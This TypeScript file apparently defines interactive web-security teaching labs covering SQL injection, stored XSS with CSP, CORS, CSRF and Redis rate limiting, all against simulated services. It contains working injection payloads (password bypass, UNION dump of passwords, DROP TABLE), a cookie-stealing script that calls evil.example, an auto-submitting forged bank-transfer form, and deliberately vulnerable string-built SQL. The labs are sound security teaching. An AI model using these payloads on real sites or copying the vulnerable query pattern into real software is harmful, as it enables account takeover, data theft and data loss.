import { code, kv, list, stats } from '../engine/panels';
import { MiniRedis } from '../engine/sim/redis';
import { SqlDb } from '../engine/sim/sql';
import { num, rid } from '../engine/sim/util';
import type { Tracer } from '../engine/tracer';
import { defineLab, type Ctx, type Input, type ListItem } from '../engine/types';
import { edges, LAN, n, WAN } from './common';

/* ------------------------------------------------------------------ */
/* SQL injection                                                       */
/* ------------------------------------------------------------------ */

const SQLI = ['string concatenation (vulnerable)', 'parameterized query (safe)'];
const SEED = `CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT, password TEXT, role TEXT);
  INSERT INTO users (username, password, role) VALUES ('admin','Adm1n!2026','admin'), ('asha','hunter2','user'), ('ben','123456','user');`;

interface SqliWorld {
  db: SqlDb;
  sent: string;
  outcome: string;
}

function login(t: Tracer, w: SqliWorld, i: Input) {
  const u = i.user ?? '';
  const p = i.pass ?? '';
  t.send('form', 'api', 'POST /login', { ms: WAN, detail: { username: u, password: p } });
  if (i.style === SQLI[1]) {
    const sql = 'SELECT id, username, role FROM users WHERE username = ? AND password = ?';
    w.sent = `${sql}\n-- params: ${JSON.stringify([u, p])}`;
    const rows = w.db.all(sql, [u, p]);
    t.work('api', 'bind input as parameters', { tone: 'secure', detail: w.sent, caption: 'The SQL text is fixed. The input is sent separately as data, so quotes and dashes are just characters in a username.' });
    t.call('api', 'db', 'SELECT … WHERE username = ? AND password = ?', `${rows.length} rows`, { tone: 'db', ms: 5 });
    w.outcome = rows.length ? `logged in as ${rows[0].username}` : 'login failed (attack neutralised)';
    t.reply('api', 'form', rows.length ? `200 welcome ${rows[0].username}` : '401 Unauthorized', { ms: WAN });
    return;
  }
  const sql = `SELECT id, username, role FROM users WHERE username = '${u}' AND password = '${p}'`;
  w.sent = sql;
  t.work('api', 'build SQL by gluing strings ⚠', {
    tone: 'err',
    detail: sql,
    caption: "The input is pasted into the SQL text. A quote in the input ends the string literal early, and the rest is executed as SQL code.",
  });
  try {
    const rows = w.db.exec(sql);
    t.call('api', 'db', sql.length > 46 ? sql.slice(0, 45) + '…' : sql, `${rows.length} rows`, { tone: 'db', backTone: rows.length ? 'err' : 'res', ms: 5, detail: `${sql}\n\n${JSON.stringify(rows, null, 2)}` });
    const tableGone = !w.db.peek("SELECT 1 FROM sqlite_master WHERE name = 'users'").length;
    if (tableGone) {
      w.outcome = 'users table DROPPED';
      t.note('The input contained a second statement and the database ran it. The users table is gone. Press "Reset lab" to restore it.', { tone: 'err', title: 'Table dropped' });
      t.reply('api', 'form', '401 Unauthorized', { ms: WAN });
      return;
    }
    w.outcome = rows.length ? `logged in as ${rows[0].username} (${rows.length} rows leaked)` : 'login failed';
    t.reply('api', 'form', rows.length ? `200 welcome ${rows[0].username}` : '401 Unauthorized', {
      ms: WAN,
      tone: rows.length ? 'err' : undefined,
      detail: rows,
      caption: rows.length ? 'The WHERE clause was rewritten by the input, so the query matched without a valid password.' : 'No match this time.',
    });
  } catch (e) {
    const msg = e instanceof Error ? e.message : String(e);
    w.outcome = `SQL error: ${msg}`;
    t.call('api', 'db', 'SELECT …', `ERROR: ${msg}`, { tone: 'db', backTone: 'err', ms: 5, detail: `${sql}\n\n${msg}` });
    t.reply('api', 'form', '500 Internal Server Error', { ms: WAN, detail: { error: msg }, caption: 'Leaking raw database errors also helps attackers map your schema.' });
  }
}

export const sqlInjection = defineLab({
  id: 'sql-injection',
  title: 'SQL injection (with a real database)',
  category: 'Web security',
  topics: ['OWASP Risks', 'Web Security', 'Relational databases'],
  summary: "Type classic payloads into a login form. With string concatenation the real SQLite engine runs the attacker's SQL: bypassing the password, dumping data, even dropping the table. Parameterized queries neutralise all of it.",
  learn: [
    'Injection happens when untrusted input becomes part of code (SQL, shell, LDAP) instead of data.',
    "admin' -- closes the string and comments out the password check.",
    "' OR '1'='1 makes the WHERE clause always true. UNION SELECT appends other data. '; DROP TABLE … runs a second statement.",
    'Fix: parameterized queries / prepared statements, always. ORMs do this for you unless you build raw SQL strings.',
    'Defence in depth: least-privilege DB users (no DROP), input validation, never show raw DB errors, and hash passwords (this demo stores them plainly on purpose).',
  ],
  tryThis: ["Username: admin' --", "Username: ' OR '1'='1' --", "Username: x' UNION SELECT id, password, role FROM users --", "Username: x'; DROP TABLE users; --", 'Switch to parameterized and try them again.'],
  nodes: [n('form', 'Login form', 'attacker', 0, 50, 'attacker types here'), n('api', 'Login API', 'server', 48, 50), n('db', 'Database', 'db', 96, 50, 'SQLite')],
  edges: edges('form-api', 'api-db'),
  settings: [{ name: 'style', label: 'Query style', type: 'select', options: SQLI }],
  init: (): SqliWorld => ({ db: new SqlDb(SEED), sent: '(nothing yet)', outcome: '—' }),
  view: (w) => ({
    panels: [code('🧾 SQL that reached the database', w.sent, undefined, true), w.db.panel('users', { title: '🗄️ users' }), stats('🎯 Outcome', { result: w.outcome }, { result: /logged in as admin|DROPPED|leaked/.test(w.outcome) ? 'err' : 'ok' })],
  }),
  actions: [
    {
      id: 'login',
      label: 'Log in',
      kind: 'primary',
      fields: [
        { name: 'user', label: 'Username', default: "admin' --" },
        { name: 'pass', label: 'Password', default: 'anything' },
      ],
      run: (t, w, i) => login(t, w, i),
    },
    {
      id: 'union',
      label: 'Payload: UNION dump all passwords',
      kind: 'danger',
      run: (t, w, i) => login(t, w, { ...i, user: "x' UNION SELECT id, username || ':' || password, role FROM users --", pass: '' }),
    },
    {
      id: 'drop',
      label: 'Payload: DROP TABLE users',
      kind: 'danger',
      run: (t, w, i) => login(t, w, { ...i, user: "x'; DROP TABLE users; --", pass: '' }),
    },
  ],
});

/* ------------------------------------------------------------------ */
/* XSS + CSP                                                           */
/* ------------------------------------------------------------------ */

const escapeHtml = (s: string) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;');

interface XssWorld {
  db: SqlDb;
  html: string;
  console: ListItem[];
  stolen: number;
}

export const xssCsp = defineLab({
  id: 'xss-csp',
  title: 'Stored XSS, output escaping and CSP',
  category: 'Web security',
  topics: ['CSP', 'OWASP Risks', 'Web Security'],
  summary: 'An attacker posts a comment containing a script. When a victim opens the page, the browser runs it and sends their cookie to the attacker. Output escaping or a Content-Security-Policy header stops it.',
  learn: [
    'Stored XSS: malicious HTML/JS saved in your database and served to other users.',
    'Escape on output: < becomes &lt;, so the browser shows the text instead of running it. Templating engines (React, Jinja) do this by default.',
    "Content-Security-Policy: script-src 'self' tells the browser to refuse inline scripts and scripts from other domains, even if one slips through.",
    'HttpOnly cookies cannot be read by JavaScript, which limits what an XSS can steal.',
  ],
  tryThis: ['Post the comment and open the page with everything off.', 'Turn on escaping, open again.', 'Turn escaping off but CSP on, open again.'],
  nodes: [
    n('attacker', 'Attacker', 'attacker', 0, 8, 'also runs evil.example'),
    n('server', 'Blog server', 'server', 50, 50),
    n('db', 'comments table', 'db', 96, 50),
    n('victim', "Victim's browser", 'browser', 0, 92, 'logged in'),
  ],
  edges: edges('attacker-server', 'server-db', 'victim-server', '~victim-attacker'),
  settings: [
    { name: 'escape', label: 'Output escaping', type: 'select', options: ['off', 'on (HTML-escape comments)'] },
    { name: 'csp', label: 'Content-Security-Policy', type: 'select', options: ['off', "on: script-src 'self'"] },
  ],
  init: (): XssWorld => ({
    db: new SqlDb("CREATE TABLE comments (id INTEGER PRIMARY KEY, author TEXT, body TEXT); INSERT INTO comments (author, body) VALUES ('ben', 'Great post on caching!');"),
    html: '(page not rendered yet)',
    console: [],
    stolen: 0,
  }),
  view: (w) => ({
    panels: [
      w.db.panel('comments', { title: '🗄️ comments' }),
      code('📄 HTML sent to the victim', w.html),
      list("🖥️ Victim's browser console", w.console.slice(0, 10)),
      stats('🕵️ Attacker', { 'cookies stolen': w.stolen }, { 'cookies stolen': w.stolen ? 'err' : 'ok' }),
    ],
  }),
  actions: [
    {
      id: 'post',
      label: 'Attacker posts a comment',
      kind: 'danger',
      fields: [{ name: 'body', label: 'Comment', type: 'textarea', default: "<script>fetch('https://evil.example/steal?c='+document.cookie)</script>" }],
      run: (t, w, i) => {
        t.send('attacker', 'server', 'POST /posts/1/comments', { ms: WAN, detail: { body: i.body } });
        w.db.run('INSERT INTO comments (author, body) VALUES (?, ?)', ['mallory', i.body]);
        t.call('server', 'db', 'INSERT INTO comments …', 'OK', { tone: 'db', caption: 'The server stores the comment as-is. Parameterized SQL prevents SQL injection, but the HTML danger is still inside the data.' });
        t.reply('server', 'attacker', '201 Created', { ms: WAN });
      },
    },
    {
      id: 'view',
      label: 'Victim opens the post',
      kind: 'primary',
      run: (t, w, i) => {
        const escape = i.escape.startsWith('on');
        const csp = i.csp.startsWith('on');
        t.send('victim', 'server', 'GET /posts/1', { ms: WAN, detail: 'Cookie: session=7f3a9c…' });
        const rows = w.db.all('SELECT author, body FROM comments ORDER BY id');
        t.call('server', 'db', 'SELECT author, body FROM comments', `${rows.length} rows`, { tone: 'db' });
        const lis = rows.map((r) => `  <li><b>${r.author}</b>: ${escape ? escapeHtml(String(r.body)) : String(r.body)}</li>`).join('\n');
        w.html = `${csp ? "Content-Security-Policy: script-src 'self'\n\n" : ''}<h1>Caching 101</h1>\n<ul>\n${lis}\n</ul>`;
        t.work('server', escape ? 'render with escaping' : 'render raw HTML ⚠', { tone: escape ? 'secure' : 'warn', detail: w.html });
        t.reply('server', 'victim', `200 text/html${csp ? ' + CSP header' : ''}`, { ms: WAN, detail: w.html });
        const evil = rows.some((r) => /<script|onerror\s*=|javascript:/i.test(String(r.body)));
        if (!evil) {
          t.work('victim', 'render page ✔', { tone: 'ok' });
          return;
        }
        if (escape) {
          w.console.unshift({ key: rid(), text: 'Comment displayed as plain text: <script>…</script>', tone: 'ok' });
          t.work('victim', 'shows the text, runs nothing', { tone: 'ok', caption: 'Escaped: the browser displays the characters of the script instead of executing it.' });
          return;
        }
        if (csp) {
          w.console.unshift({ key: rid(), text: "Refused to execute inline script because it violates the Content Security Policy directive: \"script-src 'self'\"", tone: 'warn' });
          t.work('victim', 'CSP blocked inline script', { tone: 'secure', caption: 'The HTML still contains the script, but the CSP header tells the browser not to run inline scripts. Defence in depth.' });
          return;
        }
        w.stolen++;
        w.console.unshift({ key: rid(), text: 'script executed: fetch(https://evil.example/steal?c=session=7f3a9c…)', tone: 'err' });
        t.work('victim', 'script runs!', { tone: 'err', caption: 'The browser cannot tell the attacker’s script from yours. It runs with full access to the page.' });
        t.send('victim', 'attacker', 'GET /steal?c=session=7f3a9c…', { tone: 'err', ms: WAN, caption: 'The victim’s session cookie is sent to the attacker, who can now act as the victim.' });
      },
    },
  ],
});

/* ------------------------------------------------------------------ */
/* CORS                                                                */
/* ------------------------------------------------------------------ */

interface CorsWorld {
  preflight: Map<string, number>;
  headers: string;
  results: ListItem[];
}

export const cors = defineLab({
  id: 'cors',
  title: 'CORS and preflight requests',
  category: 'Web security',
  topics: ['CORS', 'Web Security', 'What is HTTP?'],
  summary: 'JavaScript on one origin calls an API on another. The browser adds an Origin header, sends an OPTIONS preflight for non-simple requests, and only lets the page read the response if the API allows that origin.',
  learn: [
    'Same-origin policy: by default, JS on https://app.shop.com cannot read responses from https://api.shop.com (different host = different origin).',
    'CORS is the server opting in with Access-Control-Allow-Origin. The browser enforces it, not the server.',
    'Simple requests (GET/POST with basic headers) are sent directly; the browser just hides the response if not allowed. The server still ran the request.',
    'Other requests (PUT, DELETE, JSON content-type, custom headers) first send an OPTIONS preflight. If it fails, the real request is never sent.',
    'Access-Control-Max-Age lets the browser cache the preflight answer. CORS is not protection against curl or CSRF.',
  ],
  tryThis: ['GET from the allowed origin, then from evil.example.', 'PUT from the allowed origin twice: the second time the preflight is cached.', 'PUT from evil.example: blocked at the preflight.'],
  nodes: [n('page', 'Browser: JS on page', 'browser', 0, 50, 'fetch() call'), n('api', 'api.shop.com', 'server', 92, 50)],
  edges: edges('page-api'),
  settings: [{ name: 'allowed', label: 'Allowed origins (comma separated)', default: 'https://app.shop.com' }],
  init: (): CorsWorld => ({ preflight: new Map(), headers: '(none yet)', results: [] }),
  view: (w, ctx) => ({
    panels: [
      kv('🗂️ Browser preflight cache', [...w.preflight.entries()].filter(([, e]) => e > ctx.now()).map(([k, e]) => ({ key: k, value: 'allowed', expiresAt: e, ttlTotal: 10000 }))),
      code('📨 Last headers', w.headers),
      list('📜 Results', w.results.slice(0, 10)),
    ],
  }),
  actions: [
    {
      id: 'fetch',
      label: 'fetch() from the page',
      kind: 'primary',
      fields: [
        { name: 'origin', label: 'Page origin', type: 'select', options: ['https://app.shop.com', 'https://evil.example'] },
        { name: 'method', label: 'Request', type: 'select', options: ['GET /orders (simple)', 'PUT /orders/7 with JSON (preflighted)'] },
      ],
      run: (t, w, i, ctx) => {
        const allowed = (i.allowed ?? '').split(',').map((s) => s.trim()).includes(i.origin);
        const put = i.method.startsWith('PUT');
        const acao = allowed ? `Access-Control-Allow-Origin: ${i.origin}\nVary: Origin` : '(no Access-Control-Allow-Origin header)';
        t.work('page', `fetch("https://api.shop.com/${put ? 'orders/7' : 'orders'}")`, { caption: `Script running on ${i.origin} calls a different origin.` });
        if (put) {
          const key = `${i.origin} PUT`;
          const cached = (w.preflight.get(key) ?? 0) > ctx.now();
          if (cached) t.note('The browser remembers an earlier successful preflight (Max-Age), so it skips OPTIONS this time.', { title: 'Preflight cached', tone: 'ok' });
          else {
            const req = `OPTIONS /orders/7\nOrigin: ${i.origin}\nAccess-Control-Request-Method: PUT\nAccess-Control-Request-Headers: content-type`;
            t.send('page', 'api', 'OPTIONS /orders/7 (preflight)', { tone: 'warn', ms: WAN, detail: req, caption: 'PUT with a JSON body is not "simple", so the browser first asks permission.' });
            const res = allowed ? `HTTP/1.1 204 No Content\n${acao}\nAccess-Control-Allow-Methods: GET, PUT, DELETE\nAccess-Control-Allow-Headers: content-type\nAccess-Control-Max-Age: 10` : 'HTTP/1.1 204 No Content\n(no CORS headers)';
            w.headers = `${req}\n\n${res}`;
            t.reply('api', 'page', allowed ? '204 + Allow-* headers' : '204 (no CORS headers)', { ms: WAN, detail: res });
            if (!allowed) {
              t.work('page', 'CORS error: preflight failed ✖', { tone: 'err', caption: 'The browser never sends the PUT. The server data was not touched.' });
              w.results.unshift({ key: rid(), text: `${i.origin} PUT → blocked at preflight`, tone: 'err' });
              return;
            }
            w.preflight.set(key, ctx.now() + 10000);
          }
        }
        const req = `${put ? 'PUT /orders/7' : 'GET /orders'}\nOrigin: ${i.origin}\nCookie: session=…${put ? '\nContent-Type: application/json\n\n{"status":"shipped"}' : ''}`;
        t.send('page', 'api', put ? 'PUT /orders/7' : 'GET /orders', { ms: WAN, detail: req });
        t.work('api', 'handle request', { caption: 'The server processes the request normally. CORS is checked by the browser after the response comes back.' });
        const res = `HTTP/1.1 200 OK\n${acao}\nContent-Type: application/json\n\n{"orders": […]}`;
        w.headers = `${req}\n\n${res}`;
        t.reply('api', 'page', '200 OK', { ms: WAN, detail: res });
        if (allowed) {
          t.work('page', 'JS can read the response ✔', { tone: 'ok' });
          w.results.unshift({ key: rid(), text: `${i.origin} ${put ? 'PUT' : 'GET'} → allowed`, tone: 'ok' });
        } else {
          t.work('page', 'CORS error: response hidden ✖', { tone: 'err', caption: 'The response arrived, but the browser refuses to give it to the script. Note the server already ran the GET, which is why GETs must never change data.' });
          w.results.unshift({ key: rid(), text: `${i.origin} GET → response hidden (server still ran it)`, tone: 'warn' });
        }
      },
    },
  ],
});

/* ------------------------------------------------------------------ */
/* CSRF                                                                */
/* ------------------------------------------------------------------ */

const CSRF = ['none', 'SameSite=Lax session cookie', 'CSRF token in every form'];

interface CsrfWorld {
  loggedIn: boolean;
  balance: number;
  token: string;
  transfers: ListItem[];
}

function transfer(t: Tracer, w: CsrfWorld, i: Input, crossSite: boolean, amount: number, to: string) {
  const sameSite = i.defense === CSRF[1];
  const cookieSent = w.loggedIn && !(crossSite && sameSite);
  const token = crossSite ? '' : w.token;
  const from = 'victim';
  t.send(from, 'bank', 'POST /transfer', {
    ms: WAN,
    tone: crossSite ? 'err' : 'req',
    detail: `POST /transfer\nOrigin: ${crossSite ? 'https://evil.example' : 'https://bank.com'}\n${cookieSent ? 'Cookie: session=abc123' : '(no cookie: SameSite blocked it)'}\n\nto=${to}&amount=${amount}${token ? `&csrf_token=${token}` : ''}`,
    caption: crossSite
      ? cookieSent
        ? 'The browser attaches bank.com cookies to the request automatically, even though evil.example started it.'
        : 'SameSite=Lax: the browser does not attach the session cookie to a cross-site POST.'
      : 'A normal transfer from the bank’s own page, including the CSRF token from the form.',
  });
  if (!cookieSent) {
    t.reply('bank', from, '401 not logged in', { ms: WAN });
    w.transfers.unshift({ key: rid(), text: `blocked: ₹${amount} to ${to} (no session cookie)`, tone: 'ok' });
    return;
  }
  if (i.defense === CSRF[2] && token !== w.token) {
    t.work('bank', 'CSRF token missing ✖', { tone: 'secure', caption: 'The session is valid, but the form token is missing. evil.example cannot read bank.com pages, so it cannot know the token.' });
    t.reply('bank', from, '403 Forbidden', { ms: WAN });
    w.transfers.unshift({ key: rid(), text: `blocked: ₹${amount} to ${to} (bad CSRF token)`, tone: 'ok' });
    return;
  }
  w.balance -= amount;
  t.reply('bank', from, `200 sent ₹${amount} to ${to}`, { ms: WAN, tone: crossSite ? 'err' : 'ok' });
  w.transfers.unshift({ key: rid(), text: `₹${amount} → ${to}${crossSite ? ' (forged by evil.example!)' : ''}`, tone: crossSite ? 'err' : 'ok' });
}

export const csrf = defineLab({
  id: 'csrf',
  title: 'CSRF: cross-site request forgery',
  category: 'Web security',
  topics: ['OWASP Risks', 'Cookie Based Auth', 'Web Security'],
  summary: 'While you are logged in to your bank, a page on evil.example silently submits a transfer form to the bank. Your browser attaches the bank cookie. SameSite cookies or CSRF tokens stop it.',
  learn: [
    'Browsers send cookies with every request to a site, no matter which site started the request. CSRF abuses that.',
    'SameSite=Lax (default in modern browsers) keeps cookies off cross-site POSTs. SameSite=Strict is stricter still.',
    'A CSRF token is a random value embedded in your own forms and checked by the server. Other sites cannot read it.',
    'Token-based APIs (Authorization header, not cookies) are not exposed to CSRF in the same way.',
  ],
  tryThis: ['Log in, then visit evil.example with defense "none".', 'Try again with SameSite and with CSRF tokens.'],
  nodes: [n('victim', "Victim's browser", 'browser', 0, 50, 'logged in to bank.com'), n('evil', 'evil.example', 'attacker', 48, 6, 'free-movies page'), n('bank', 'bank.com', 'bank', 96, 50)],
  edges: edges('victim-bank', 'victim-evil'),
  settings: [{ name: 'defense', label: 'Defense', type: 'select', options: CSRF }],
  init: (): CsrfWorld => ({ loggedIn: false, balance: 10000, token: rid(16), transfers: [] }),
  view: (w, ctx: Ctx) => ({
    panels: [
      stats('🏦 Account', { balance: `₹${w.balance}`, session: w.loggedIn ? 'logged in' : 'logged out' }, { balance: w.balance < 10000 ? 'warn' : 'ok' }),
      kv('🍪 Cookies for bank.com', w.loggedIn ? [{ key: 'session', value: 'abc123', meta: ctx.settings.defense === CSRF[1] ? 'HttpOnly; Secure; SameSite=Lax' : 'HttpOnly; Secure; SameSite=None' }] : []),
      list('📜 Transfers', w.transfers.slice(0, 10)),
    ],
  }),
  actions: [
    {
      id: 'login',
      label: 'Log in to bank.com',
      kind: 'primary',
      run: (t, w, i) => {
        t.send('victim', 'bank', 'POST /login', { ms: WAN });
        w.loggedIn = true;
        t.reply('bank', 'victim', '200 · Set-Cookie: session', { ms: WAN, detail: `Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=${i.defense === CSRF[1] ? 'Lax' : 'None'}` });
      },
    },
    { id: 'legit', label: 'Transfer ₹500 to a friend (on bank.com)', run: (t, w, i) => transfer(t, w, i, false, 500, 'friend') },
    {
      id: 'evil',
      label: 'Visit evil.example while logged in',
      kind: 'danger',
      run: (t, w, i) => {
        t.send('victim', 'evil', 'GET /free-movies', { ms: WAN });
        t.reply('evil', 'victim', '200 HTML + hidden form', {
          ms: WAN,
          tone: 'err',
          detail: '<form action="https://bank.com/transfer" method="POST" id="f">\n  <input name="to" value="attacker">\n  <input name="amount" value="5000">\n</form>\n<script>document.getElementById("f").submit()</script>',
          caption: 'The page contains an invisible form pointing at bank.com and submits it automatically.',
        });
        t.work('victim', 'auto-submit form to bank.com', { tone: 'err' });
        transfer(t, w, i, true, 5000, 'attacker');
      },
    },
  ],
});

/* ------------------------------------------------------------------ */
/* Rate limiting                                                       */
/* ------------------------------------------------------------------ */

const RL = ['fixed window (INCR + EXPIRE)', 'sliding window log (sorted set)', 'token bucket'];
const IP = '203.0.113.7';

interface RlWorld {
  redis: MiniRedis;
  allowed: number;
  blocked: number;
}

function limiter(w: RlWorld, i: Input, now: number): { ok: boolean; cmd: string; back: string; remaining: number; retry: number } {
  const limit = num(i.limit, 5);
  const win = num(i.window, 10);
  if (i.algo === RL[0]) {
    const bucket = Math.floor(now / (win * 1000));
    const key = `rl:${IP}:${bucket}`;
    const c = w.redis.incr(key);
    if (c === 1) w.redis.expire(key, win);
    const retry = Math.ceil(((bucket + 1) * win * 1000 - now) / 1000);
    return { ok: c <= limit, cmd: `INCR ${key}${c === 1 ? ` + EXPIRE ${win}` : ''}`, back: `(integer) ${c}`, remaining: Math.max(0, limit - c), retry };
  }
  if (i.algo === RL[1]) {
    const key = `rl:log:${IP}`;
    const log = (JSON.parse(w.redis.get(key) ?? '[]') as number[]).filter((ts) => ts > now - win * 1000);
    const ok = log.length < limit;
    if (ok) log.push(now);
    w.redis.set(key, JSON.stringify(log), win);
    const retry = ok ? 0 : Math.ceil((log[0] + win * 1000 - now) / 1000);
    return { ok, cmd: `ZREMRANGEBYSCORE (older than ${win}s); ZCARD; ${ok ? 'ZADD now' : ''}`, back: `${log.length} in window`, remaining: Math.max(0, limit - log.length), retry };
  }
  const key = `rl:bucket:${IP}`;
  const st = JSON.parse(w.redis.get(key) ?? JSON.stringify({ tokens: limit, ts: now })) as { tokens: number; ts: number };
  const rate = limit / win;
  st.tokens = Math.min(limit, st.tokens + ((now - st.ts) / 1000) * rate);
  st.ts = now;
  const ok = st.tokens >= 1;
  if (ok) st.tokens -= 1;
  w.redis.set(key, JSON.stringify({ tokens: Number(st.tokens.toFixed(2)), ts: st.ts }));
  return { ok, cmd: `refill ${rate.toFixed(1)} tokens/s, take 1`, back: `${st.tokens.toFixed(2)} tokens left`, remaining: Math.floor(st.tokens), retry: ok ? 0 : Math.ceil((1 - st.tokens) / rate) };
}

function oneRequest(t: Tracer, w: RlWorld, i: Input, now: number, k: number) {
  t.send('client', 'api', `GET /search #${k}`, { ms: 2 });
  const r = limiter(w, i, now);
  t.call('api', 'redis', r.cmd, r.back, { tone: 'cache', backTone: r.ok ? 'ok' : 'warn', ms: LAN });
  if (r.ok) w.allowed++;
  else w.blocked++;
  t.reply('api', 'client', r.ok ? '200 OK' : '429 Too Many Requests', {
    ms: 2,
    detail: `X-RateLimit-Limit: ${num(i.limit, 5)}\nX-RateLimit-Remaining: ${r.remaining}${r.ok ? '' : `\nRetry-After: ${r.retry}`}`,
    caption: r.ok ? `Allowed. ${r.remaining} left.` : `Over the limit. The client should wait ${r.retry} s (Retry-After) before trying again.`,
  });
}

export const rateLimiting = defineLab({
  id: 'rate-limiting',
  title: 'Rate limiting with Redis',
  category: 'Web security',
  topics: ['Throttling', 'Server Security', 'API Security Best Practices', 'Redis'],
  summary: 'Limit each client to N requests per window. Compare fixed window, sliding window log and token bucket algorithms, all stored in Redis so every API server shares the same counters.',
  learn: [
    'Rate limits protect against brute force, scraping and accidental overload, and keep usage fair between clients.',
    'Fixed window: INCR a counter per time bucket. Simple, but allows bursts of 2× at the boundary between windows.',
    'Sliding log: store timestamps and count those in the last N seconds. Accurate, but uses more memory.',
    'Token bucket: tokens refill at a steady rate; each request takes one. Allows short bursts but enforces the average rate.',
    'Reply 429 Too Many Requests with Retry-After. Store counters in Redis (atomic INCR) so the limit holds across many servers.',
  ],
  tryThis: ['Burst 8 requests with each algorithm (Reset between).', 'Token bucket: burst, wait 4 s, then send single requests.'],
  nodes: [n('client', 'Client', 'client', 0, 50, `IP ${IP}`), n('api', 'API + limiter', 'gateway', 48, 50, 'middleware'), n('redis', 'Redis', 'cache', 96, 50, 'shared counters')],
  edges: edges('client-api', 'api-redis'),
  settings: [
    { name: 'algo', label: 'Algorithm', type: 'select', options: RL, reset: true },
    { name: 'limit', label: 'Limit (requests)', type: 'number', default: '5' },
    { name: 'window', label: 'Window (seconds)', type: 'number', default: '10' },
  ],
  init: (ctx: Ctx): RlWorld => ({ redis: new MiniRedis(ctx.now), allowed: 0, blocked: 0 }),
  view: (w) => ({
    panels: [kv('⚡ Redis', w.redis.entries()), stats('📊 Requests', { allowed: w.allowed, 'blocked (429)': w.blocked }, { 'blocked (429)': w.blocked ? 'warn' : 'ok' })],
    nodes: { api: { badge: `${w.allowed} ok · ${w.blocked} blocked`, tone: w.blocked ? 'warn' : 'ok' } },
  }),
  tick: (w) => {
    w.redis.sweep();
  },
  actions: [
    { id: 'one', label: 'Send 1 request', kind: 'primary', run: (t, w, i, ctx) => oneRequest(t, w, i, ctx.now(), 1) },
    {
      id: 'burst',
      label: 'Burst: 8 requests in 1 second',
      run: (t, w, i, ctx) => {
        const now = ctx.now();
        for (let k = 0; k < 8; k++) oneRequest(t, w, i, now + k * 120, k + 1);
      },
    },
  ],
});

export const securityLabs = [sqlInjection, xssCsp, cors, csrf, rateLimiting];
